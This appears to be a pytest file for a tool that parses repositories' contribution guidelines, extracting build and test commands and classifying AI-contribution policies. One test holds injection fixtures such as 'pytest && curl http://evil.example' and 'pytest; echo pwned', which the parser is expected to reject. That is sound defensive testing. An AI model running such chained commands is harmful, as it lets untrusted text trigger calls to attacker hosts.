"""Tests for CONTRIBUTING.md, AGENTS.md, and PR template policy parsing."""

from oss_contrib.models import AIPolicyStatus
from oss_contrib.policy import analyze_guidelines_texts, load_guidelines_from_directory


def test_detects_explicit_ai_ban_and_evidence_line():
    texts = {
        "CONTRIBUTING.md": (
            "# Contributing\n\n"
            "Please run `pytest` before opening a PR.\n"
            "Policy: No AI-generated pull requests are accepted in this repository.\n"
        )
    }

    guidelines = analyze_guidelines_texts("org/strict-repo", texts)

    assert guidelines.ai_policy == AIPolicyStatus.EXPLICIT_BAN
    assert any("AI-generated" in line for line in guidelines.ai_policy_evidence)
    assert "pytest" in guidelines.test_commands


def test_detects_ai_disclosure_dco_conventional_commits_and_commands():
    texts = {
        ".github/CONTRIBUTING.md": (
            "## Pull Requests\n"
            "- Use Conventional Commits (`feat:`, `fix:`).\n"
            "- Every commit must include a `Signed-off-by` line (DCO).\n"
            "- AI-assisted contributions are allowed if disclosed in the PR description.\n"
            "- Run checks:\n```bash\nruff check .\nuv run pytest\n```\n"
        ),
        "AGENTS.md": (
            "## Agent Instructions\n"
            "Run `npm run build` if modifying docs.\n"
        ),
        ".github/PULL_REQUEST_TEMPLATE.md": (
            "## Summary\n\n## Tests Run\n- [ ] Unit tests pass\n"
        ),
    }

    guidelines = analyze_guidelines_texts("org/friendly-repo", texts)

    assert guidelines.ai_policy == AIPolicyStatus.DISCLOSURE_REQUIRED
    assert guidelines.conventional_commits is True
    assert guidelines.requires_dco_signoff is True
    assert "ruff check ." in guidelines.lint_commands
    assert "uv run pytest" in guidelines.test_commands
    assert "npm run build" in guidelines.build_commands
    assert guidelines.pr_template is not None
    assert "## Tests Run" in guidelines.pr_template


def test_detects_assignment_and_pre_discussion_requirements():
    texts = {
        "CONTRIBUTING.md": (
            "Before coding, please ask to be assigned to the issue first.\n"
            "Also discuss major changes in an issue before opening a PR.\n"
        )
    }

    guidelines = analyze_guidelines_texts("org/gated-repo", texts)

    assert guidelines.requires_issue_assignment is True
    assert guidelines.requires_pre_discussion is True


def test_load_guidelines_from_local_directory_reads_standard_paths(tmp_path):
    (tmp_path / ".github").mkdir()
    (tmp_path / "CONTRIBUTING.md").write_text(
        "Run `pytest -q` to verify fixes.\n", encoding="utf-8"
    )
    (tmp_path / ".github" / "PULL_REQUEST_TEMPLATE.md").write_text(
        "### What changed?\n", encoding="utf-8"
    )

    guidelines = load_guidelines_from_directory("local/sample", tmp_path)

    assert "CONTRIBUTING.md" in guidelines.found_files
    assert ".github/PULL_REQUEST_TEMPLATE.md" in guidelines.found_files
    assert "pytest -q" in guidelines.test_commands
    assert "### What changed?" in (guidelines.pr_template or "")


def test_extracts_ci_workflow_commands_readme_contribute_issue_template_and_forbidden_paths():
    texts = {
        "README.md": (
            "# Project\n\n## Intro\nHello\n\n"
            "## Contribute\nSubmissions welcome. Only submit tutorials built from scratch.\n"
        ),
        "ISSUE_TEMPLATE.md": "Please submit only tutorials built from scratch.\n",
        "AGENTS.md": (
            "Do not modify `migrations/` or `vendor/`.\n"
            "Never edit `package-lock.json`.\n"
        ),
        ".github/workflows/ci.yml": (
            "jobs:\n  test:\n    steps:\n"
            "      - run: ruff check src tests\n"
            "      - run: pytest -q\n"
        ),
    }

    guidelines = analyze_guidelines_texts("org/ci-aware", texts)

    assert "README.md" in guidelines.found_files
    assert "ISSUE_TEMPLATE.md" in guidelines.found_files
    assert ".github/workflows/ci.yml" in guidelines.found_files
    assert "ruff check src tests" in guidelines.ci_commands
    assert "pytest -q" in guidelines.ci_commands
    assert "migrations/" in guidelines.forbidden_paths
    assert "vendor/" in guidelines.forbidden_paths
    assert "package-lock.json" in guidelines.forbidden_paths


def test_rejects_shell_injection_and_config_filenames_in_extracted_commands():
    texts = {
        "CONTRIBUTING.md": (
            "Check `pytest.ini` and `mypy.ini` and `tox.ini`.\n"
            "Do not run `pytest; echo pwned` or `npm test && curl http://evil`.\n"
            "Run `python -c \"import os\"` is unsafe.\n"
            "Safe command: `pytest -q`.\n"
        ),
        ".github/workflows/ci.yml": (
            "steps:\n"
            "  - run: pytest && curl http://evil.example\n"
            "  - run: ruff check src\n"
        ),
    }

    guidelines = analyze_guidelines_texts("org/malicious", texts)

    assert guidelines.test_commands == ["pytest -q"]
    assert guidelines.ci_commands == ["ruff check src"]


def test_ai_policy_required_table_and_real_world_variants():
    cases = [
        # Required 10 cases from spec
        ("We do not accept contributions generated by large language models or AI tools.", AIPolicyStatus.EXPLICIT_BAN),
        ("AI-generated contributions are not accepted.", AIPolicyStatus.EXPLICIT_BAN),
        ("Please do not use ChatGPT or Copilot to write your pull request.", AIPolicyStatus.EXPLICIT_BAN),
        ("Contributions written with AI assistance will be closed without review.", AIPolicyStatus.EXPLICIT_BAN),
        ("Use of generative AI in this project is prohibited.", AIPolicyStatus.EXPLICIT_BAN),
        ("This project has a strict no-LLM policy.", AIPolicyStatus.EXPLICIT_BAN),
        ("Pull requests created by bots or automated tools are not welcome.", AIPolicyStatus.EXPLICIT_BAN),
        ("You must not submit code you did not write yourself, including code produced by AI.", AIPolicyStatus.EXPLICIT_BAN),
        ("If you used an AI tool, please say so in the PR description.", AIPolicyStatus.DISCLOSURE_REQUIRED),
        ("Please run pytest before submitting.", AIPolicyStatus.SILENT),
        # 15 additional real-world variants
        ("Do not open PRs generated by Claude, Cursor, or ChatGPT.", AIPolicyStatus.EXPLICIT_BAN),
        ("No LLM-written PRs or AI slop will be tolerated.", AIPolicyStatus.EXPLICIT_BAN),
        ("Automated pull requests or LLM-assisted code are strictly forbidden.", AIPolicyStatus.EXPLICIT_BAN),
        ("Only human-written contributions are accepted here.", AIPolicyStatus.EXPLICIT_BAN),
        ("We reject any PR that was written by an AI coding assistant.", AIPolicyStatus.EXPLICIT_BAN),
        ("AI-generated patches are disallowed in this codebase.", AIPolicyStatus.EXPLICIT_BAN),
        ("Contributors may not submit code authored by generative AI.", AIPolicyStatus.EXPLICIT_BAN),
        ("Submissions created with Copilot or GPT models will be rejected automatically.", AIPolicyStatus.EXPLICIT_BAN),
        ("Please refrain from using LLMs to generate pull requests.", AIPolicyStatus.EXPLICIT_BAN),
        ("All code must be hand-written by humans; machine-generated PRs are blocked.", AIPolicyStatus.EXPLICIT_BAN),
        ("You are welcome to use AI tools as long as you disclose it in your PR.", AIPolicyStatus.DISCLOSURE_REQUIRED),
        ("AI assistance is permitted if noted in the pull request template.", AIPolicyStatus.DISCLOSURE_REQUIRED),
        ("AI agents and automated PRs are welcome here.", AIPolicyStatus.EXPLICITLY_ALLOWED),
        ("We generally discourage Copilot unless a maintainer pre-approves the approach.", AIPolicyStatus.AMBIGUOUS),
        ("Install with pip install -e . and run black before pushing.", AIPolicyStatus.SILENT),
        # Ban safety checks (must never miss a real ban)
        ("We do not accept PRs assisted by AI.", AIPolicyStatus.EXPLICIT_BAN),
        ("Do not submit LLM-generated code.", AIPolicyStatus.EXPLICIT_BAN),
        ("No AI PRs allowed in this repo.", AIPolicyStatus.EXPLICIT_BAN),
    ]
    for idx, (text, expected) in enumerate(cases):
        g = analyze_guidelines_texts(f"org/case-{idx}", {"CONTRIBUTING.md": text + "\n"})
        assert g.ai_policy == expected, f"Failed for case {idx}: {text!r} -> got {g.ai_policy}"


def test_readme_never_triggers_ambiguous_and_agent_files_act_as_weak_allow():
    # Step 5a: README product descriptions must never create AMBIGUOUS
    for repo, readme in (
        ("colombo-77/Trapman", "**An endless honeypot maze for AI attack agents**.\n"),
        ("brunnojob/cifuse", "- Runs offline after loading. No backend, account, AI key or deps.\n"),
        ("brunnojob/patchscope", "Analysis runs locally without AI or API keys.\n"),
    ):
        g = analyze_guidelines_texts(repo, {"README.md": readme})
        assert g.ai_policy == AIPolicyStatus.SILENT, f"{repo} got {g.ai_policy}"

    # Step 4: CLAUDE.md / AGENTS.md / .cursorrules without ban or restriction => SILENT (disclose by default)
    for repo, fname, content in (
        ("chardet/chardet", "CLAUDE.md", "# CLAUDE.md\nRun pytest -q before pushing.\n"),
        ("dateutil/dateutil", "AGENTS.md", "# Instructions for AI agents\nRun pytest.\n"),
        ("ferboiar/timon", "CLAUDE.md", "# Timon - instrucciones para Claude Code\nUse node --test.\n"),
        ("org/cursor", ".cursorrules", "Prefer small focused diffs.\n"),
    ):
        g = analyze_guidelines_texts(repo, {fname: content})
        assert g.ai_policy == AIPolicyStatus.SILENT, f"{repo} ({fname}) got {g.ai_policy}"


def test_restricted_policy_conditions_for_bottle_requests_tabulate_and_tqdm():
    from oss_contrib.explainer import build_contribution_summary
    from oss_contrib.models import DiffCheckResult, VerificationReport

    bottle_agents = (
        "- The title of issues or pull requests MUST be prefixed with `🤖` or `[AI]`.\n"
        "- Commit messages MUST disclose AI usage in their commit message, preferrable with an `ai-assisted-by:` line.\n"
        "- Explicitly license all your contributions as public domain.\n"
        "- Review issues or pull requests before submitting them.\n"
        "- Do not open more than one AI generated or assisted issue or pull request at a time.\n"
    )
    gb = analyze_guidelines_texts("bottlepy/bottle", {"AGENTS.md": bottle_agents})
    assert gb.ai_policy == AIPolicyStatus.RESTRICTED
    assert "max_open_ai_prs:1" in gb.ai_policy_conditions
    assert "title_prefix:[AI]" in gb.ai_policy_conditions
    assert "required_commit_trailer:ai-assisted-by" in gb.ai_policy_conditions
    assert "public_domain_license" in gb.ai_policy_conditions
    assert gb.is_eligible_for_automation()[0] is True

    requests_policy = (
        "No LLM bots in `Co-authored-by:`s.\n"
        "Absolutely **no** unsupervised agentic tools like OpenClaw.\n"
        "If you used LLM tools during development, you may still submit – but you must remove any LLM co-author tags and take full ownership of every line.\n"
    )
    gr = analyze_guidelines_texts("psf/requests", {".github/AI_POLICY.md": requests_policy})
    assert gr.ai_policy == AIPolicyStatus.RESTRICTED
    assert "no_bot_coauthor" in gr.ai_policy_conditions
    assert "human_review_required" in gr.ai_policy_conditions

    tabulate_contrib = (
        "5. **A person must be the author.** We accept contributions made with the help of AI. We do not accept automated contributions.\n"
        "- We may reject a contribution that has an AI agent or a bot as an author.\n"
        "- An automated contribution is one that an agent or a bot submits without a responsible person.\n"
        "- Links to a valid issue with reproduction steps.\n"
    )
    gt = analyze_guidelines_texts("astanin/python-tabulate", {"CONTRIBUTING.md": tabulate_contrib})
    assert gt.ai_policy == AIPolicyStatus.RESTRICTED
    assert "no_bot_author" in gt.ai_policy_conditions
    assert "human_review_required" in gt.ai_policy_conditions

    tqdm_contrib = (
        "- AI-assisted commits should be clearly marked (`Co-authored-by` or `Assisted-by`) using the syntax `Provider Model <email>`.\n"
    )
    gq = analyze_guidelines_texts("tqdm/tqdm", {"CONTRIBUTING.md": tqdm_contrib})
    assert gq.ai_policy == AIPolicyStatus.DISCLOSURE_REQUIRED

    # Explainer obeys RESTRICTED conditions: [AI] title prefix & commit trailer, and respects no_bot_coauthor
    summary_bottle = build_contribution_summary(
        repo_full_name="bottlepy/bottle",
        issue_number=10,
        issue_title="Fix cookie parsing",
        agent_summary="Fixed parsing.",
        guidelines=gb,
        diff_check=DiffCheckResult(passed=True, files_changed=["bottle.py"], insertions=2, deletions=1),
        verification=VerificationReport(passed=True, checks=[]),
    )
    assert summary_bottle.pr_title.startswith("[AI] ")
    assert "ai-assisted-by:" in summary_bottle.commit_message.lower()

    summary_req = build_contribution_summary(
        repo_full_name="psf/requests",
        issue_number=11,
        issue_title="Fix header case",
        agent_summary="Fixed header.",
        guidelines=gr,
        diff_check=DiffCheckResult(passed=True, files_changed=["src/requests/models.py"], insertions=2, deletions=1),
        verification=VerificationReport(passed=True, checks=[]),
    )
    assert "co-authored-by:" not in summary_req.commit_message.lower()


def test_llm_policy_classifier_verbatim_quote_tiebreak_cache_and_human_review(tmp_path):
    from oss_contrib.config import EngineSettings
    from oss_contrib.explainer import build_contribution_summary
    from oss_contrib.models import DiffCheckResult, VerificationReport
    from oss_contrib.policy import clear_policy_classifier_cache, fetch_guidelines_from_github
    from oss_contrib.store import RunStore

    clear_policy_classifier_cache()

    # Removed override_ai_ban / allow_unknown_ai_policy flags
    cfg = EngineSettings()
    assert not hasattr(cfg, "allow_unknown_ai_policy")

    # 1. Regex ban always wins ties even if LLM says EXPLICITLY_ALLOWED
    g_tie = analyze_guidelines_texts(
        "org/tiebreak",
        {"CONTRIBUTING.md": "This project has a strict no-LLM policy."},
        llm_classifier=lambda repo, files: {
            "status": "EXPLICITLY_ALLOWED",
            "evidence_quote": "This project has a strict no-LLM policy.",
            "source_file": "CONTRIBUTING.md",
            "confidence": 99,
        },
    )
    assert g_tie.ai_policy == AIPolicyStatus.EXPLICIT_BAN

    # 2. Hallucinated quote (not substring in source files) MUST be rejected -> falls back to AMBIGUOUS when AI text present
    g_fake_quote = analyze_guidelines_texts(
        "org/hallucinated",
        {"CONTRIBUTING.md": "Our stance on Copilot is evolving depending on maintainer bandwidth."},
        llm_classifier=lambda repo, files: {
            "status": "EXPLICITLY_ALLOWED",
            "evidence_quote": "AI tools are totally welcome here",
            "source_file": "CONTRIBUTING.md",
            "confidence": 95,
        },
    )
    assert g_fake_quote.ai_policy == AIPolicyStatus.AMBIGUOUS
    assert g_fake_quote.needs_human_review is True
    assert g_fake_quote.is_eligible_for_automation()[0] is False

    # 3. Low confidence LLM output -> AMBIGUOUS -> queued in store human review list
    calls = {"n": 0}

    def _ambig_llm(repo, files):
        calls["n"] += 1
        return {
            "status": "EXPLICITLY_ALLOWED",
            "evidence_quote": "Let's discuss AI tools case by case.",
            "source_file": ".github/AI_NOTES.md",
            "confidence": 45,
        }

    class _GH:
        def __init__(self, note: str):
            self.note = note

        def get_file_content(self, repo, path, *, ref=None):
            if repo == "acme/demo" and path == ".github/AI_NOTES.md":
                return self.note
            if repo == "acme/demo" and path == "README.md":
                return "# Demo\nSimple library.\n"
            return None

        def list_directory(self, repo, path="", *, ref=None):
            if repo == "acme/demo" and path == ".github":
                return ["AI_NOTES.md"]
            return []

    gh = _GH("Let's discuss AI tools case by case.")
    g1 = fetch_guidelines_from_github(gh, "acme/demo", llm_classifier=_ambig_llm)
    assert g1.ai_policy == AIPolicyStatus.AMBIGUOUS
    assert g1.needs_human_review is True
    assert g1.ai_policy_source_file == ".github/AI_NOTES.md"
    assert "case by case" in (g1.ai_policy_evidence[0] if g1.ai_policy_evidence else "")

    # Cache hit for identical (repo, governance_hash) avoids calling LLM again
    g2 = fetch_guidelines_from_github(gh, "acme/demo", llm_classifier=_ambig_llm)
    assert calls["n"] == 1 and g2.ai_policy == AIPolicyStatus.AMBIGUOUS

    # Cache invalidates when governance file changes
    gh.note = "Use of AI assistance is fine if mentioned in the PR."
    _ = fetch_guidelines_from_github(gh, "acme/demo", llm_classifier=lambda r, f: {
        "status": "DISCLOSURE_REQUIRED",
        "evidence_quote": "Use of AI assistance is fine if mentioned in the PR.",
        "source_file": ".github/AI_NOTES.md",
        "confidence": 92,
    })

    # Human review list stores AMBIGUOUS with evidence
    store = RunStore(tmp_path / "hr.db")
    store.record_policy_rejection(
        "acme/demo",
        12,
        ai_policy=g1.ai_policy.value,
        reason="Ambiguous AI policy requires human review",
        source_file=g1.ai_policy_source_file,
        evidence_quote=g1.ai_policy_evidence[0],
        confidence=g1.ai_policy_confidence,
        needs_human_review=True,
        repo_level=True,
    )
    hr = store.list_human_review_policies()
    assert len(hr) == 1
    assert hr[0]["repo_full_name"] == "acme/demo"
    assert hr[0]["source_file"] == ".github/AI_NOTES.md"
    assert "case by case" in hr[0]["evidence_quote"]

    # 4. SILENT proceeds AND always includes AI disclosure in PR body even if include_ai_disclosure=False
    g_silent = analyze_guidelines_texts("org/silent", {"CONTRIBUTING.md": "Run pytest before submitting."})
    assert g_silent.ai_policy == AIPolicyStatus.SILENT
    assert g_silent.is_eligible_for_automation()[0] is True
    summary = build_contribution_summary(
        repo_full_name="org/silent",
        issue_number=1,
        issue_title="Fix bug",
        agent_summary="Fixed.",
        diff_check=DiffCheckResult(passed=True, files_changed=["a.py"], insertions=1, deletions=1),
        verification=VerificationReport(passed=True, detected_stack="python"),
        guidelines=g_silent,
        include_ai_disclosure=False,
    )
    assert "oss-contrib-engine" in summary.pr_body
    assert "AI" in summary.pr_body


def test_policy_fails_closed_on_all_classifier_failure_modes_and_never_caches() -> None:
    clean_gov = {"CONTRIBUTING.md": "Please run pytest and ruff before opening a PR."}
    kw_gov = {"CONTRIBUTING.md": "Let us know if you used an AI assistant for this patch."}

    # 1. LLM is None/not configured on governance with AI keyword -> AMBIGUOUS (never SILENT)
    g_none_kw = analyze_guidelines_texts("org/none-kw", kw_gov, llm_classifier=None, force_refresh=True)
    assert g_none_kw.ai_policy == AIPolicyStatus.AMBIGUOUS
    assert g_none_kw.ai_policy_reason == "classifier_unavailable"

    # 2. LLM returns None (timeout/quota/parse failure) -> AMBIGUOUS & never cached
    g_ret_none = analyze_guidelines_texts(
        "org/ret-none", clean_gov, llm_classifier=lambda r, t: None
    )
    assert g_ret_none.ai_policy == AIPolicyStatus.AMBIGUOUS
    assert g_ret_none.ai_policy_reason == "classifier_unavailable"
    # Subsequent call with working classifier must NOT hit a cached failure
    g_ret_ok = analyze_guidelines_texts(
        "org/ret-none",
        clean_gov,
        llm_classifier=lambda r, t: {"status": "SILENT", "evidence_quote": "", "source_file": "", "confidence": 85},
    )
    assert g_ret_ok.ai_policy == AIPolicyStatus.SILENT

    # 3. LLM returns garbage dict -> AMBIGUOUS & never cached
    g_garbage = analyze_guidelines_texts(
        "org/garbage", clean_gov, llm_classifier=lambda r, t: {"garbage": 123}
    )
    assert g_garbage.ai_policy == AIPolicyStatus.AMBIGUOUS
    assert g_garbage.ai_policy_reason == "classifier_unavailable"

    # 4. LLM returns ban with non-verbatim quote -> retries once; still bad -> AMBIGUOUS
    calls = {"n": 0}

    def _bad_quote_then_bad(repo: str, texts: dict[str, str]):
        calls["n"] += 1
        return {
            "status": "EXPLICIT_BAN",
            "evidence_quote": "Fabricated quote not in file",
            "source_file": "CONTRIBUTING.md",
            "confidence": 95,
        }

    g_bad_q = analyze_guidelines_texts("org/bad-quote", clean_gov, llm_classifier=_bad_quote_then_bad)
    assert calls["n"] == 2
    assert g_bad_q.ai_policy == AIPolicyStatus.AMBIGUOUS
    assert g_bad_q.ai_policy_reason == "classifier_unavailable"

    # Retry succeeds when second call returns a valid verbatim quote
    retry_calls = {"n": 0}

    def _bad_then_good(repo: str, texts: dict[str, str]):
        retry_calls["n"] += 1
        if retry_calls["n"] == 1:
            return {
                "status": "EXPLICIT_BAN",
                "evidence_quote": "Not verbatim",
                "source_file": "CONTRIBUTING.md",
                "confidence": 95,
            }
        return {
            "status": "EXPLICIT_BAN",
            "evidence_quote": "Please run pytest and ruff before opening a PR.",
            "source_file": "CONTRIBUTING.md",
            "confidence": 95,
        }

    g_retry_ok = analyze_guidelines_texts("org/retry-ok", clean_gov, llm_classifier=_bad_then_good)
    assert retry_calls["n"] == 2
    assert g_retry_ok.ai_policy == AIPolicyStatus.EXPLICIT_BAN

    # 5. LLM raises exception -> caught, AMBIGUOUS, never cached
    def _boom(repo: str, texts: dict[str, str]):
        raise RuntimeError("classifier crashed")

    g_exc = analyze_guidelines_texts("org/boom", clean_gov, llm_classifier=_boom)
    assert g_exc.ai_policy == AIPolicyStatus.AMBIGUOUS
    assert g_exc.ai_policy_reason == "classifier_unavailable"


def test_unseen_ban_wordings_mock_llm_vs_unavailable() -> None:
    unseen_cases = [
        "PRs that appear to be machine-written will be closed.",
        "We're a human-only project. Please write your own code.",
        "Submissions authored by autonomous agents will be rejected.",
        "Using Claude, Cursor or similar tools to generate patches is against our rules.",
    ]
    for idx, line in enumerate(unseen_cases):
        texts = {"CONTRIBUTING.md": f"Setup guide.\n\n{line}\n"}
        g_mock = analyze_guidelines_texts(
            f"org/unseen-mock-{idx}",
            texts,
            llm_classifier=lambda r, t, q=line: {
                "status": "EXPLICIT_BAN",
                "evidence_quote": q,
                "source_file": "CONTRIBUTING.md",
                "confidence": 95,
            },
            force_refresh=True,
        )
        assert g_mock.ai_policy == AIPolicyStatus.EXPLICIT_BAN, f"Expected EXPLICIT_BAN for: {line}"

        g_unavail = analyze_guidelines_texts(
            f"org/unseen-none-{idx}",
            texts,
            llm_classifier=None,
            force_refresh=True,
        )
        assert g_unavail.ai_policy == AIPolicyStatus.AMBIGUOUS, f"Expected AMBIGUOUS (not SILENT) for: {line}"
        assert g_unavail.ai_policy != AIPolicyStatus.SILENT


def test_readme_ai_mention_with_clean_contributing_stays_silent() -> None:
    g = analyze_guidelines_texts(
        "org/ai-product-clean-contrib",
        {
            "README.md": "# SuperBot\nAn autonomous AI agent and LLM copilot framework built with Claude and GPT.",
            "CONTRIBUTING.md": "Fork the repo, run pytest, and open a pull request.",
        },
        llm_classifier=None,
        force_refresh=True,
    )
    assert g.ai_policy == AIPolicyStatus.SILENT


def test_policy_classifier_input_windowing_24k() -> None:
    from oss_contrib.policy import _build_policy_classifier_input

    padding = "x" * 9000
    needle = "Submissions authored by autonomous agents will be rejected."
    texts = {"CONTRIBUTING.md": f"Header start.\n{padding}\n{needle}\n{padding}"}
    out = _build_policy_classifier_input(texts)
    assert len(out) <= 24000
    assert "Header start." in out
    assert needle in out
    assert len(out) < len(texts["CONTRIBUTING.md"])


def test_multi_rule_unmodeled_or_unsatisfiable_becomes_ambiguous() -> None:
    policy_text = (
        "# AI Policy\n"
        "- No LLM bots in Co-authored-by.\n"
        "- Absolutely no unsupervised agentic tools.\n"
    )
    texts = {".github/AI_POLICY.md": policy_text}

    # 1. Unmodeled rule (rule_id: null) => whole repo becomes AMBIGUOUS with all quotes
    g_unmodeled = analyze_guidelines_texts(
        "org/unmodeled-rule",
        texts,
        llm_classifier=lambda r, t: {
            "status": "RESTRICTED",
            "evidence_quote": "- No LLM bots in Co-authored-by.",
            "source_file": ".github/AI_POLICY.md",
            "confidence": 90,
            "rules": [
                {
                    "quote": "- No LLM bots in Co-authored-by.",
                    "rule_id": "no_bot_coauthor",
                    "engine_can_comply": True,
                    "reason": "Engine omits bot co-author trailers.",
                },
                {
                    "quote": "- Absolutely no unsupervised agentic tools.",
                    "rule_id": None,
                    "engine_can_comply": True,
                    "reason": "Unmodeled constraint.",
                },
            ],
        },
        force_refresh=True,
    )
    assert g_unmodeled.ai_policy == AIPolicyStatus.AMBIGUOUS
    assert g_unmodeled.needs_human_review is True
    assert "- No LLM bots in Co-authored-by." in g_unmodeled.ai_policy_evidence
    assert "- Absolutely no unsupervised agentic tools." in g_unmodeled.ai_policy_evidence

    # 2. engine_can_comply=false => whole repo becomes AMBIGUOUS with all quotes
    g_cant = analyze_guidelines_texts(
        "org/cant-comply",
        texts,
        llm_classifier=lambda r, t: {
            "status": "RESTRICTED",
            "evidence_quote": "- No LLM bots in Co-authored-by.",
            "source_file": ".github/AI_POLICY.md",
            "confidence": 95,
            "rules": [
                {
                    "quote": "- No LLM bots in Co-authored-by.",
                    "rule_id": "no_bot_coauthor",
                    "engine_can_comply": True,
                    "reason": "Can omit trailer.",
                },
                {
                    "quote": "- Absolutely no unsupervised agentic tools.",
                    "rule_id": "no_unsupervised_agents",
                    "engine_can_comply": False,
                    "reason": "Autonomous engine cannot satisfy no_unsupervised_agents.",
                },
            ],
        },
        force_refresh=True,
    )
    assert g_cant.ai_policy == AIPolicyStatus.AMBIGUOUS
    assert g_cant.needs_human_review is True
    assert "- Absolutely no unsupervised agentic tools." in g_cant.ai_policy_evidence


